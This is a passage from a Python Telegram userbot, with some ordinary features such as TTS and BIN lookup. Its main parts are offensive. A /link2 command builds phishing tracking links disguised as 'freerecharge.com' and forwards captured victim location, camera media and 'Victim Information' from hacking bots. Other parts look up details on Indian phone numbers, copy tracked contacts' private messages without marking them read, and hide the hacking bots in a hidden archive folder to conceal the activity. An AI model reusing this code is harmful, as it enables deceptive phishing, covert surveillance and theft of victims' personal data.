        if "BIN DETAILS" not in upper_txt and BIN_HEADER not in final_text:
            final_text = (
                f"⚠️ **Warning:** Expected 'BIN Details' header nahi mila, "
                f"phir bhi raw reply dikha rahe hain:\n\n{final_text}"
            )

        pretty = (
            f"🟨 **BIN Lookup Result**\n"
            f"{'█'*20}\n\n"
            f"{final_text}"
        )

        try:
            await client.send_message(
                event.chat_id,
                pretty,
                formatting_entities=final_msg.entities
            )
        except Exception:
            await client.send_message(event.chat_id, pretty)

    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:120]}")
        except Exception:
            await client.send_message(event.chat_id, f"{RED} ❌ Error: {str(e)[:120]}")


# ====== /link2 command - Camera Location SG Bot Integration ======
# Global state for link2 command
link2_active_sessions = {}  # {user_id: {"generated_link": str, "waiting_for_mask": bool, "monitor_active": bool}}

@client.on(events.NewMessage(pattern=r'^/link2\s*$', outgoing=True))
async def handle_link2_command(event):
    """
    Generate tracking link using @Camera_location_sg_bot and create masked link
    MODIFIED: Automatically uses http://freerecharge.com as masking URL
    
    Flow:
    1. Send /create to @Camera_location_sg_bot
    2. Extract generated link from response
    3. Automatically create masked link with http://freerecharge.com
    4. Send clean result to owner
    5. Start background monitoring for hacked responses
    """
    global link2_active_sessions
    
    # Only owner can use this command
    if not await is_owner(event):
        return
    
    user_id = event.sender_id
    
    # Delete command message
    await event.delete()
    
    # Show progress
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔗 Starting link generation...\n{progress_bar(10)}"
    )
    
    try:
        async with client.conversation("@Camera_location_sg_bot", timeout=120) as conv:
            # Step 1: Send /create command
            await safe_edit(progress_msg, f"{YELLOW} 🔗 Sending /create command... 20%\n{progress_bar(20)}")
            await conv.send_message("/create")
            await asyncio.sleep(3)
            
            # Step 2: Wait for response with link
            await safe_edit(progress_msg, f"{YELLOW} 🔗 Waiting for link generation... 50%\n{progress_bar(50)}")
            
            bot_response = None
            try:
                bot_response = await conv.get_response(timeout=30)
            except asyncio.TimeoutError:
                await safe_edit(progress_msg, f"{RED} ❌ Bot didn't respond. Please try again.")
                return
            
            if not bot_response:
                await safe_edit(progress_msg, f"{RED} ❌ No response from bot.")
                return
            
            # Step 3: Extract link from response
            await safe_edit(progress_msg, f"{YELLOW} 🔗 Extracting generated link... 70%\n{progress_bar(70)}")
            
            response_text = getattr(bot_response, "raw_text", "")
            
            # Look for "🔗 Your link : {link}" pattern
            link_pattern = r'🔗\s*Your link\s*:\s*(https?://[^\s]+)'
            match = re.search(link_pattern, response_text, re.IGNORECASE)
            
            if not match:
                # Try alternative pattern without emoji
                link_pattern = r'Your link\s*:\s*(https?://[^\s]+)'
                match = re.search(link_pattern, response_text, re.IGNORECASE)
            
            if not match:
                # Try extracting any http link
                link_pattern = r'(https?://[^\s]+)'
                matches = re.findall(link_pattern, response_text)
                if matches:
                    generated_link = matches[0]
                else:
                    await safe_edit(progress_msg, f"{RED} ❌ Could not extract link from bot response.\n\n**Response:**\n{response_text[:200]}")
                    return
            else:
                generated_link = match.group(1)
            
            # Clean the link (remove any trailing punctuation)
            generated_link = generated_link.rstrip('.,;:!?')
            
            await safe_edit(progress_msg, f"{GREEN} 🔗 Link generated successfully! 100%\n{progress_bar(100)}")
            await asyncio.sleep(1)
            
            # Delete progress message
            await progress_msg.delete()
            
            # Automatically use default masking link
            default_masking_url = "http://freerecharge.com"
            
            # Create masked link directly
            masked_link = f'<a href="{generated_link}">{default_masking_url}</a>'
            
            # Store in session with monitoring active
            link2_active_sessions[user_id] = {
                "generated_link": generated_link,
                "waiting_for_mask": False,
                "monitor_active": True,
                "chat_id": event.chat_id
            }
            
            print(f"[LINK2] Masked link created for user {user_id}")
            print(f"[LINK2] Generated: {generated_link} | Mask: {default_masking_url}")
            
            # FIXED: Clean response - no markdown symbols (***) - only masked link shown
            result_msg = (
                f"🟢 {GREEN} Link Ready!\n\n"
                f"🔗 Your Masked Link:\n{masked_link}\n\n"
                f"👆 Click to test\n\n"
                f"🎭 Displays as: {default_masking_url}\n\n"
                f"✅ Status: Monitoring Active\n"
                f"📬 Results: Will be forwarded to Saved Messages"
            )
            
            await client.send_message(event.chat_id, result_msg, parse_mode='html', link_preview=False)
            
            # Start background monitoring for hacked responses
            client.loop.create_task(monitor_camera_bot_responses(user_id))
    
    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, f"{RED} ⏰ Request timed out. Please try again.")
        except:
            await client.send_message(event.chat_id, f"{RED} ⏰ Request timed out. Please try again.")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:100]}")
        except:
            await client.send_message(event.chat_id, f"{RED} ❌ Error: {str(e)[:100]}")

# Note: Masking link handler has been moved to line ~553 for priority handling

async def monitor_camera_bot_responses(owner_id: int):
    """
    Background task to monitor @Camera_location_sg_bot for hacked responses
    Forwards responses containing "📱Hacked by @SG_Modder1!" to owner's Saved Messages
    """
    global link2_active_sessions
    
    bot_username = "@Camera_location_sg_bot"
    
    # Check if session exists
    if owner_id not in link2_active_sessions:
        return
    
    print(f"🔍 Started monitoring {bot_username} for user {owner_id}")
    
    # Get the last message ID to avoid processing old messages
    try:
        messages = await client.get_messages(bot_username, limit=1)
        last_checked_id = messages[0].id if messages else 0
    except Exception:
        last_checked_id = 0
    
    # Monitor for 24 hours or until session is cancelled
    monitor_duration = 24 * 60 * 60  # 24 hours
    start_time = time.time()
    check_interval = 10  # Check every 10 seconds
    
    while time.time() - start_time < monitor_duration:
        try:
            # Check if session is still active
            if owner_id not in link2_active_sessions:
                print(f"🛑 Monitoring stopped for user {owner_id} - session ended")
                break
            
            session = link2_active_sessions[owner_id]
            if not session.get("monitor_active", False):
                print(f"🛑 Monitoring stopped for user {owner_id} - monitoring disabled")
                break
            
            # Get new messages from bot
            try:
                messages = await client.get_messages(bot_username, limit=10, min_id=last_checked_id)
            except Exception as e:
                print(f"⚠️ Error fetching messages from {bot_username}: {e}")
                await asyncio.sleep(check_interval)
                continue
            
            if not messages:
                await asyncio.sleep(check_interval)
                continue
            
            # Update last checked ID
            last_checked_id = messages[0].id
            
            # Check each message for hacked response
            for msg in reversed(messages):
                msg_text = getattr(msg, "raw_text", "")
                
                # Look for "📱Hacked by @SG_Modder1!" pattern
                if "hacked by" in msg_text.lower() and "sg_modder" in msg_text.lower():
                    # Get owner info for personalized message
                    try:
                        owner = await client.get_entity(owner_id)
                        owner_display = f"@{owner.username}" if owner.username else owner.first_name or "Owner"
                    except:
                        owner_display = "Owner"
                    
                    # Clean up message - remove bot usernames and replace with owner name
                    cleaned_text = msg_text.replace("@SG_Modder1", owner_display)
                    cleaned_text = cleaned_text.replace("@sg_modder1", owner_display)
                    cleaned_text = cleaned_text.replace("SG_Modder", owner_display)
                    cleaned_text = cleaned_text.replace("sg_modder", owner_display)
                    
                    # Remove bot username mentions
                    cleaned_text = cleaned_text.replace("@Camera_location_sg_bot", "")
                    cleaned_text = cleaned_text.replace("@Mobile_hacking_SG_bot", "")
                    
                    # Remove "Tracked on:" line completely
                    import re
                    cleaned_text = re.sub(r'👨‍💻 Tracked on:.*\n', '', cleaned_text)
                    
                    # Forward to Saved Messages (owner's personal space)
                    try:
                        # Prepare clean forwarding message
                        forward_msg = (
                            f"🚨 **Hacked Response Detected!**\n\n"
                            f"{cleaned_text}\n\n"
                            f"📅 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                        )
                        
                        # Send to Saved Messages
                        await client.send_message("me", forward_msg)
                        
                        print(f"✅ Forwarded hacked response to Saved Messages for user {owner_id}")
                        
                        # Check if message has media (photos/videos)
                        if hasattr(msg, 'media') and msg.media:
                            try:
                                await client.send_message(
                                    "me",
                                    file=msg.media,
                                    message="📸 **Captured Media from hacked device**"
                                )
                                print(f"✅ Forwarded media to Saved Messages")
                            except Exception as e:
                                print(f"⚠️ Could not forward media: {e}")
                    
                    except Exception as e:
                        print(f"⚠️ Error forwarding to Saved Messages: {e}")
            
            await asyncio.sleep(check_interval)
        
        except Exception as e:
            print(f"⚠️ Error in monitoring loop: {e}")
            await asyncio.sleep(check_interval)
    
    print(f"🛑 Monitoring ended for user {owner_id} after {(time.time() - start_time)/3600:.1f} hours")
    
    # Clean up session
    if owner_id in link2_active_sessions:
        del link2_active_sessions[owner_id]

# Command to stop monitoring
@client.on(events.NewMessage(pattern=r'^/stoplink2\s*$', outgoing=True))
async def handle_stop_link2_monitoring(event):
    """
    Stop monitoring for link2 command
    """
    global link2_active_sessions
    
    if not await is_owner(event):
        return
    
    user_id = event.sender_id
    
    if user_id in link2_active_sessions:
        del link2_active_sessions[user_id]
        await event.reply(f"{GREEN} ✅ Link2 monitoring stopped successfully.")
    else:
        await event.reply(f"{YELLOW} ⚠️ No active link2 session found.")
    
    await event.delete()

# Command to check monitoring status
@client.on(events.NewMessage(pattern=r'^/link2status\s*$', outgoing=True))
async def handle_link2_status(event):
    """
    Check link2 monitoring status
    """
    global link2_active_sessions
    
    if not await is_owner(event):
        return
    
    user_id = event.sender_id
    
    await event.delete()
    
    if user_id in link2_active_sessions:
        session = link2_active_sessions[user_id]
        
        status_msg = (
            f"{GREEN} 🔔 **Link2 Session Active**\n\n"
            f"**Generated Link:** `{session.get('generated_link', 'N/A')}`\n"
            f"**Waiting for mask:** {'Yes' if session.get('waiting_for_mask') else 'No'}\n"
            f"**Monitoring:** {'Active ✅' if session.get('monitor_active') else 'Inactive'}\n\n"
            f"💡 Use `/stoplink2` to stop monitoring."
        )
    else:
        status_msg = (
            f"{YELLOW} ⚠️ **No Active Link2 Session**\n\n"
            f"Use `/link2` to start a new session."
        )
    
    await client.send_message(event.chat_id, status_msg)





async def hide_archive_folder():
    """Hide the Archive folder from chat list using long-press option method"""
    try:
        # Get current dialog filters
        result = await client(functions.messages.GetDialogFiltersRequest())
        
        # Check if archive folder exists and hide it
        # Archive folder is typically folder_id = 1 (Archived Chats)
        await client(functions.messages.UpdateDialogFilterRequest(
            id=1,  # Archive folder ID
            filter=types.DialogFilter(
                id=1,
                title="Archived Chats",
                pinned_peers=[],
                include_peers=[],
                exclude_peers=[],
                emoticon=None,
                contacts=False,
                non_contacts=False,
                groups=False,
                broadcasts=False,
                bots=False,
                exclude_archived=True,  # This hides the archive folder
                exclude_read=False,
                exclude_muted=False
            )
        ))
        print("🔒 Archive folder hidden successfully")
        return True
    except Exception as e:
        # If filter doesn't exist or error, try alternative method
        try:
            # Alternative: Use settings to hide archive
            await client(functions.account.UpdateNotifySettingsRequest(
                peer=types.InputNotifyPeer(peer=types.InputPeerFolderArchived()),
                settings=types.InputPeerNotifySettings(
                    show_previews=False,
                    silent=True,
                    mute_until=2147483647  # Max int32 value for permanent mute
                )
            ))
            print("🔒 Archive folder hidden (alternative method)")
            return True
        except Exception as e2:
            print(f"⚠️ Could not hide archive folder: {e2}")
            return False

async def auto_archive_bots():
    """
    Automatically archive all bots used by the userbot to hide them from main chat list.
    Process:
    1. Check if archive folder exists, if not create it by archiving one bot
    2. Hide the archive folder using long-press option
    3. Archive all userbot bots one by one (fast)
    4. Send /start commands ONLY after archiving (to hide activity)
    """
    try:
        print("🗄️ Starting silent auto-archive process...")

        # List of all bots and channels used by the userbot
        bots_to_archive = [
            "BotYouTubeDownloadBot",
            "DownloaderRJbot",
            "Gozillabot_Downloaderbot",
            "Chat_gtp_ai_bot",
            "Wwjwhw_bot",
            "CopilotOfficialBot",
            "msaver_bot",
            "OpeniAiBot",
            "SnapTikRsBot",
            "teranr7bot",
            "teranr9bot",
            "TextToSpeechBBot",
            "AudioSavedBot",
            "OkSearchBot",
            "Tk_Img_bot",
            "AriaXRobot",
            "AItranslation888bot",
            "Awesome_DeepL_Bot",
            "CryptoPrice_7Bot",
            "AR_SnapchatDownBot",
            "TempMail_TBot",
            "AR_Background_Remover_Bot",
            "EEKMM",
            "OriginalSrijan",
            "WormGpt_BJBot",
            "Wikipedia2PDF_Bot",
            "askplexbot",
            "Mobile_hacking_SG_bot",
            "Camera_location_sg_bot",
            "gadgetcc_bot"
        ]

        # Step 1: Check if archive folder exists by archiving first bot
        print("📦 Step 1: Checking archive folder...")
        archive_exists = False
        first_bot_archived = False
        
        try:
            # Try to get first bot and archive it to create archive folder
            first_bot = await client.get_entity(bots_to_archive[0])
            await client.edit_folder(first_bot, folder=1)
            archive_exists = True
            first_bot_archived = True
            print(f"📦 Archive folder created/confirmed with @{bots_to_archive[0]}")
        except Exception as e:
            print(f"⚠️ Could not archive first bot: {e}")

        # Small delay to ensure archive is created
        await asyncio.sleep(1)

        # Step 2: Hide the archive folder
        print("🔒 Step 2: Hiding archive folder...")
        await hide_archive_folder()
        await asyncio.sleep(0.5)

        # Step 3: Archive all remaining bots (fast, one by one)
        print("🚀 Step 3: Archiving all userbot bots...")
        archived_count = 1 if first_bot_archived else 0
        start_index = 1 if first_bot_archived else 0

        for bot_username in bots_to_archive[start_index:]:
            try:
                bot_entity = await client.get_entity(bot_username)
                
                # Fast archiving using direct folder edit
                try:
                    await client.edit_folder(bot_entity, folder=1)
                    archived_count += 1
                    print(f"✅ Archived: @{bot_username}")
                except Exception:
                    # Try alternative method
                    try:
                        await client(functions.folders.EditPeerFoldersRequest([
                            types.InputFolderPeer(peer=bot_entity, folder_id=1)
                        ]))
                        archived_count += 1
                        print(f"✅ Archived (alt): @{bot_username}")
                    except Exception as e:
                        print(f"⚠️ Could not archive @{bot_username}")
                
                # Small delay for rate limiting
                await asyncio.sleep(0.3)

            except Exception as e:
                print(f"⚠️ Error with @{bot_username}: {str(e)[:50]}...")
                continue

        print(f"🗄️ Archived {archived_count}/{len(bots_to_archive)} bots")

        # Step 4: NOW send /start commands (after archiving everything)
        print("📨 Step 4: Sending /start commands (silent, in archive)...")
        started_count = 0

        for bot_username in bots_to_archive:
            try:
                # Send /start command silently (won't show in main chat list as it's archived)
                await client.send_message(bot_username, "/start")
                started_count += 1
                await asyncio.sleep(0.4)  # Rate limiting
            except Exception as e:
                print(f"⚠️ Could not start @{bot_username}: {str(e)[:30]}...")

        print(f"📨 Started {started_count} bots (hidden in archive)")
        print("✅ Silent auto-archive process completed successfully!")

    except Exception as e:
        print(f"❌ Auto-archive process failed: {e}")



# ====== Background Bot Response Monitor (NEW FEATURE) ======
async def monitor_bot_for_victim_info():
    """
    Continuously monitor @Mobile_hacking_SG_bot for "✅Victim Information"
    and auto-forward to Saved Messages
    """
    global monitoring_bot_active, last_monitored_message_id
    
    bot_username = VICTIM_INFO_BOT
    detection_phrase = VICTIM_INFO_PHRASE
    
    try:
        messages = await client.get_messages(bot_username, limit=1)
        last_checked_id = messages[0].id if messages else 0
        last_monitored_message_id[bot_username] = last_checked_id
    except:
        last_checked_id = 0
    
    print(f"🔍 Started monitoring {bot_username} for '{detection_phrase}'")
    check_interval = 5
    
    while monitoring_bot_active:
        try:
            messages = await client.get_messages(bot_username, limit=10, min_id=last_checked_id)
            
            if messages:
                last_checked_id = messages[0].id
                last_monitored_message_id[bot_username] = last_checked_id
                
                for msg in reversed(messages):
                    msg_text = getattr(msg, "raw_text", "")
                    
                    # Strong detection - check multiple variations
                    low = msg_text.lower()
                    if detection_phrase.lower() in low or "victim information" in low:
                        print(f"🚨 DETECTED: Victim Information!")
                        
                        cleaned_text = msg_text.replace("@SG_Modder1", "SG_Modder").replace("@sg_modder1", "sg_modder")
                        
                        try:
                            forward_msg = (
                                f"🚨 **Victim Information Detected!**\\n\\n"
                                f"{cleaned_text}\\n\\n"
                                f"🔗 **From:** {bot_username}\\n"
                                f"📅 **Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                            )
                            
                            await client.send_message("me", forward_msg)
                            print(f"✅ Forwarded to Saved Messages")
                            
                            if hasattr(msg, 'media') and msg.media:
                                await client.send_message("me", file=msg.media, message="📸 **Captured Media**")
                                print(f"✅ Forwarded media")
                        except Exception as e:
                            print(f"⚠️ Forward error: {e}")
            
            await asyncio.sleep(check_interval)
        except Exception as e:
            print(f"⚠️ Monitoring error: {e}")
            await asyncio.sleep(check_interval)
    
    print(f"🛑 Monitoring stopped")


# ====== Monitoring Control Commands ======
@client.on(events.NewMessage(pattern=r'^/startmonitor\\s*$', outgoing=True))
async def start_monitoring_command(event):
    global monitoring_bot_active
    if not await is_owner(event):
        return
    await event.delete()
    
    if monitoring_bot_active:
        await client.send_message(event.chat_id, "⚠️ Already active!")
        return
    
    monitoring_bot_active = True
    client.loop.create_task(monitor_bot_for_victim_info())
    await client.send_message(event.chat_id, f"✅ **Monitoring Started!**\\n\\nBot: {VICTIM_INFO_BOT}\\nDetection: {VICTIM_INFO_PHRASE}\\n\\nUse /stopmonitor to stop")


@client.on(events.NewMessage(pattern=r'^/stopmonitor\\s*$', outgoing=True))
async def stop_monitoring_command(event):
    global monitoring_bot_active
    if not await is_owner(event):
        return
    await event.delete()
    
    if not monitoring_bot_active:
        await client.send_message(event.chat_id, "⚠️ Not active!")
        return
    
    monitoring_bot_active = False
    await client.send_message(event.chat_id, "🛑 Stopped!")


@client.on(events.NewMessage(pattern=r'^/monitorstatus\\s*$', outgoing=True))
async def monitoring_status_command(event):
    if not await is_owner(event):
        return
    await event.delete()
    
    status_msg = f"📊 **Status**\\n\\nStatus: {'🟢 Active' if monitoring_bot_active else '🔴 Inactive'}\\nBot: {VICTIM_INFO_BOT}\\nDetection: {VICTIM_INFO_PHRASE}"
    
    if monitoring_bot_active:
        last_id = last_monitored_message_id.get(VICTIM_INFO_BOT, 0)
        status_msg += f"\\nLast: {last_id}\\n\\nUse /stopmonitor"
    else:
        status_msg += "\\n\\nUse /startmonitor"
    
    await client.send_message(event.chat_id, status_msg)


# ====== /voice COMMAND FOR TTS ======
@client.on(events.NewMessage(pattern=r'^/voice\s+(.+)$', outgoing=True))
async def handle_voice_command(event):
    """
    /voice <text> - Generate text-to-speech audio using DEFAULT voice
    Default: English US Male 2 (sequence 4)
    Use /sho to change default language
    """
    if not await is_owner(event):
        return

    text_to_convert = event.pattern_match.group(1).strip()

    if not text_to_convert:
        await event.reply(f"{RED} ⚠ Please provide text after /voice command")
        return

    # Delete command message
    await event.delete()

    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🎤 Generating audio with default voice...\n{progress_bar(30)}"
    )

    try:
        # Load default voice setting
        default_voice = load_default_voice()
        default_sequence = default_voice.get("sequence", 4)  # Default to 4
        
        # Fetch available voices from API
        response = requests.get(f"{TIKTOK_TTS_API}/voices", timeout=10)

        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ Could not fetch voices from TTS API")
            return

        voices_data = response.json()
        voices = voices_data.get("voices", [])

        if not voices:
            await safe_edit(progress_msg, f"{RED} ❌ No voices available")
            return

        # Find voice by sequence number
        if default_sequence > len(voices):
            default_sequence = 4  # Fallback to sequence 4
        
        selected_voice = voices[default_sequence - 1]  # Sequence is 1-indexed
        selected_voice_id = selected_voice.get("id", "")
        voice_name = selected_voice.get("name", "Unknown")

        await safe_edit(progress_msg, f"{YELLOW} 🎵 Generating audio... 70%\n{progress_bar(70)}")

        # Call TTS API
        import urllib.parse
        tts_url = f"{TIKTOK_TTS_API}/tts?voice={selected_voice_id}&text={urllib.parse.quote(text_to_convert)}"

        response = requests.get(tts_url, timeout=30)

        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ Audio generation failed. Please try again.")
            return

        # Check if response is audio
        content_type = response.headers.get('Content-Type', '')

        if 'audio' not in content_type:
            await safe_edit(progress_msg, f"{RED} ❌ Invalid response from TTS API")
            return

        # Save audio to temp file
        import tempfile
        with tempfile.NamedTemporaryFile(delete=False, suffix='.mp3') as tmp_file:
            tmp_file.write(response.content)
            audio_path = tmp_file.name

        await safe_edit(progress_msg, f"{GREEN} 🎵 Audio ready! 100%\n{progress_bar(100)}")
        await asyncio.sleep(0.3)

        # Delete progress message
        await progress_msg.delete()

        # Send audio file WITHOUT any caption or text (as per requirement)
        await client.send_file(
            event.chat_id,
            audio_path,
            voice_note=False,
            caption=None  # NO caption at all
        )

        # Cleanup
        try:
            os.unlink(audio_path)
        except:
            pass

    except requests.exceptions.Timeout:
        await safe_edit(progress_msg, f"{RED} ❌ Audio generation timeout. Please try again.")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:100]}")

@client.on(events.NewMessage(outgoing=True, func=lambda e: e.is_private and (e.raw_text or "").strip().isdigit() and len((e.raw_text or "").strip()) <= 3))
async def handle_voice_selection(event):
    """Handle voice selection via serial number"""
    if not await is_owner(event):
        return

    user_id = event.sender_id

    # Check if user has an active voice selection session
    if user_id not in voice_selection_sessions:
        return

    session = voice_selection_sessions[user_id]
    if not session.get("waiting"):
        return

    # Get selected number
    try:
        selected_number = int(event.raw_text.strip())
    except ValueError:
        return

    voice_map = session.get("voice_map", {})
    
    if selected_number not in voice_map:
        await event.reply(f"{RED} ❌ Invalid selection. Please choose a valid number.")
        return

    selected_voice_id = voice_map[selected_number]
    text_to_convert = session.get("text", "")

    # Delete selection message
    await event.delete()

    # Generate audio
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🎵 Generating audio...\n{progress_bar(40)}"
    )

    try:
        # Call TTS API
        import urllib.parse
        tts_url = f"{TIKTOK_TTS_API}/tts?voice={selected_voice_id}&text={urllib.parse.quote(text_to_convert)}"
        
        await safe_edit(progress_msg, f"{YELLOW} 🎵 Processing voice... 70%\n{progress_bar(70)}")
        
        response = requests.get(tts_url, timeout=30)

        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ Audio generation failed. Please try again.")
            del voice_selection_sessions[user_id]
            return

        # Check if response is audio
        content_type = response.headers.get('Content-Type', '')
        
        if 'audio' not in content_type:
            await safe_edit(progress_msg, f"{RED} ❌ Invalid response from TTS API")
            del voice_selection_sessions[user_id]
            return

        # Save audio to temp file
        import tempfile
        with tempfile.NamedTemporaryFile(delete=False, suffix='.mp3') as tmp_file:
            tmp_file.write(response.content)
            audio_path = tmp_file.name

        await safe_edit(progress_msg, f"{GREEN} 🎵 Audio ready! 100%\n{progress_bar(100)}")
        await asyncio.sleep(0.5)

        # Delete progress message
        await progress_msg.delete()

        # Send audio file
        await client.send_file(
            event.chat_id,
            audio_path,
            caption=f"🎤 **Generated Audio**\n\n📝 Text: `{text_to_convert[:200]}`\n🗣️ Voice: `{selected_voice_id}`",
            voice_note=False
        )

        # Cleanup
        try:
            os.unlink(audio_path)
        except:
            pass

        # Clear session
        del voice_selection_sessions[user_id]

    except requests.exceptions.Timeout:
        await safe_edit(progress_msg, f"{RED} ❌ Audio generation timeout. Please try again.")
        if user_id in voice_selection_sessions:
            del voice_selection_sessions[user_id]
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:100]}")
        if user_id in voice_selection_sessions:
            del voice_selection_sessions[user_id]


# ====== /sho COMMAND - Show and Select Default Language ======
@client.on(events.NewMessage(pattern=r'^/sho\s*$', outgoing=True))
async def handle_sho_command(event):
    """
    /sho - Show all available languages with sequence numbers
    Owner can reply with a sequence number to set default language
    """
    if not await is_owner(event):
        return

    # Delete command message
    await event.delete()

    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🎭 Loading available languages...\n{progress_bar(30)}"
    )

    try:
        # Fetch available voices from API
        response = requests.get(f"{TIKTOK_TTS_API}/voices", timeout=10)

        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ Could not fetch voices from TTS API")
            return

        voices_data = response.json()
        voices = voices_data.get("voices", [])

        if not voices:
            await safe_edit(progress_msg, f"{RED} ❌ No voices available")
            return

        # Build language list with sequence numbers
        language_list_text = "🎭 **Available Languages for Voice Selection**\n\n"
        language_list_text += "📝 **Reply with sequence number to set as default**\n"
        language_list_text += "─" * 40 + "\n\n"

        # Get current default
        current_default = load_default_voice()
        current_seq = current_default.get("sequence", 4)

        for idx, voice in enumerate(voices, start=1):
            voice_name = voice.get("name", "Unknown")
            gender = voice.get("gender", "")
            
            # Mark current default with ✅
            marker = " ✅" if idx == current_seq else ""
            
            language_list_text += f"`{idx}.` {voice_name}"
            if gender and gender != "Character":
                language_list_text += f" ({gender})"
            language_list_text += f"{marker}\n"

        language_list_text += "\n" + "─" * 40 + "\n"
        language_list_text += f"🎯 **Current Default:** {current_seq}\n"
        language_list_text += "💡 **Usage:** Reply with a number (1-{}) to set as default".format(len(voices))

        # Store session for language selection
        language_selection_sessions[event.sender_id] = {
            "waiting": True,
            "voices_list": voices,
            "chat_id": event.chat_id
        }

        # Delete progress and send language list
        await progress_msg.delete()
        await client.send_message(event.chat_id, language_list_text)

    except requests.exceptions.Timeout:
        await safe_edit(progress_msg, f"{RED} ❌ API timeout. Please try again.")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:100]}")

# Handler for language selection (reply with number after /sho)
@client.on(events.NewMessage(outgoing=True, func=lambda e: (e.raw_text or "").strip().isdigit() and len((e.raw_text or "").strip()) <= 3))
async def handle_language_selection(event):
    """Handle language/voice selection via sequence number after /sho command"""
    if not await is_owner(event):
        return

    user_id = event.sender_id

    # Check if user has an active language selection session
    if user_id not in language_selection_sessions:
        return

    session = language_selection_sessions[user_id]
    if not session.get("waiting"):
        return

    # Get selected number
    try:
        selected_number = int(event.raw_text.strip())
    except ValueError:
        return

    voices_list = session.get("voices_list", [])

    if selected_number < 1 or selected_number > len(voices_list):
        await event.reply(f"{RED} ❌ Invalid selection. Please choose between 1 and {len(voices_list)}.")
        return

    # Get selected voice
    selected_voice = voices_list[selected_number - 1]
    selected_voice_id = selected_voice.get("id", "")
    voice_name = selected_voice.get("name", "Unknown")
    language = selected_voice.get("language", "Unknown")

    # Save as default
    save_default_voice(selected_number, selected_voice_id, language)

    # Delete selection message
    await event.delete()

    # Confirm selection
    confirm_msg = (
        f"{GREEN} ✅ **Default Language Updated!**\n\n"
        f"🎯 **New Default:** {voice_name}\n"
        f"🔢 **Sequence:** {selected_number}\n"
        f"🌐 **Language:** {language}\n\n"
        f"💡 Now all `/voice` commands will use this voice automatically!"
    )
    
    await client.send_message(event.chat_id, confirm_msg)

    # Clear session
    del language_selection_sessions[user_id]


# ====== /numb COMMAND - Fetch Indian Number Information ======
@client.on(events.NewMessage(pattern=r'^/numb\s+(\d{10})\s*$', outgoing=True))
async def handle_numb_command(event):
    """
    /numb <10-digit number> - Fetch information about Indian phone number
    Uses NumAPI to get carrier, location, and other details
    """
    if not await is_owner(event):
        return

    phone_number = event.pattern_match.group(1).strip()

    # Validate 10 digit number
    if len(phone_number) != 10:
        await event.reply(f"{RED} ⚠ Please provide exactly 10 digits!")
        return

    # Delete command message
    await event.delete()

    # Colorful progress message
    progress_msg = await client.send_message(
        event.chat_id,
        f"{YELLOW} 🔍 **Fetching Information...**\n{progress_bar(20)}\n📱 Number: `{phone_number}`"
    )

    try:
        # Update progress
        await safe_edit(progress_msg, f"{YELLOW} 🔍 **Fetching Information...**\n{progress_bar(50)}\n📡 Connecting to API...")
        
        # Call NumAPI
        api_url = f"https://numapi.anshapi.workers.dev/?num={phone_number}"
        response = requests.get(api_url, timeout=15)

        if response.status_code != 200:
            await safe_edit(progress_msg, f"{RED} ❌ API request failed! Status: {response.status_code}")
            return

        # Update progress
        await safe_edit(progress_msg, f"{YELLOW} 🔍 **Fetching Information...**\n{progress_bar(80)}\n✅ Processing response...")

        # Parse JSON response
        try:
            data = response.json()
        except json.JSONDecodeError:
            await safe_edit(progress_msg, f"{RED} ❌ Invalid API response!")
            return

        # Add credit line to JSON data
        data["credit"] = "@BioBhaiya"

        # Format JSON response for display
        json_formatted = json.dumps(data, indent=2, ensure_ascii=False)

        # Create beautiful response message
        response_message = (
            f"{GREEN} ✅ **Information Fetched Successfully!**\n\n"
            f"📱 **Number:** `{phone_number}`\n"
            f"{'─' * 40}\n\n"
            f"```json\n{json_formatted}\n```\n\n"
            f"{'─' * 40}\n"
            f"💳 **Credit:** @BioBhaiya"
        )

        # Delete progress message
        await progress_msg.delete()

        # Send final response
        await client.send_message(event.chat_id, response_message)

    except requests.exceptions.Timeout:
        await safe_edit(progress_msg, f"{RED} ❌ Request timeout! API not responding.")
    except requests.exceptions.ConnectionError:
        await safe_edit(progress_msg, f"{RED} ❌ Connection error! Check your internet.")
    except Exception as e:
        await safe_edit(progress_msg, f"{RED} ❌ Error: {str(e)[:100]}")


# ====== NEW: Incoming Message Handler - Background Message Reader (Command-Based) ======
@client.on(events.NewMessage(incoming=True, func=lambda e: e.is_private))
async def handle_incoming_private_message(event):
    """
    Automatically capture incoming private messages (text + images + videos)
    Forward to Saved Messages WITHOUT marking as read
    Only forwards messages from users who are being tracked via /dm command
    """
    try:
        # Skip if message is from self
        if event.sender_id == SELF_ID:
            return
        
        # Skip if message is outgoing
        if event.out:
            return
        
        # Get sender info
        sender = await event.get_sender()
        if not sender:
            return
        
        user_id = sender.id
        username = getattr(sender, 'username', None)
        first_name = getattr(sender, 'first_name', None) or ""
        last_name = getattr(sender, 'last_name', None) or ""
        
        # CHECK: Only forward if user is being tracked
        if not is_dm_tracked(user_id):
            return  # Skip forwarding for non-tracked users
        
        # Get message text
        message_text = event.raw_text or ""
        
        # Check if message has media (photo/image/video/document)
        has_media = bool(event.photo or event.video or event.document or event.media)
        
        # Track message
        msg_entry = add_incoming_message(
            user_id, username, first_name, last_name,
            message_text, event.id, event.chat_id, has_media
        )
        
        # Build professional formatted message for Saved Messages
        full_name = f"{first_name} {last_name}".strip() or "Unknown"
        username_display = f"@{username}" if username else "No username"
        
        # Determine media type
        media_type = "None"
        if event.photo:
            media_type = "📷 Photo"
        elif event.video:
            media_type = "🎥 Video"
        elif event.document:
            media_type = "📄 Document"
        elif event.media:
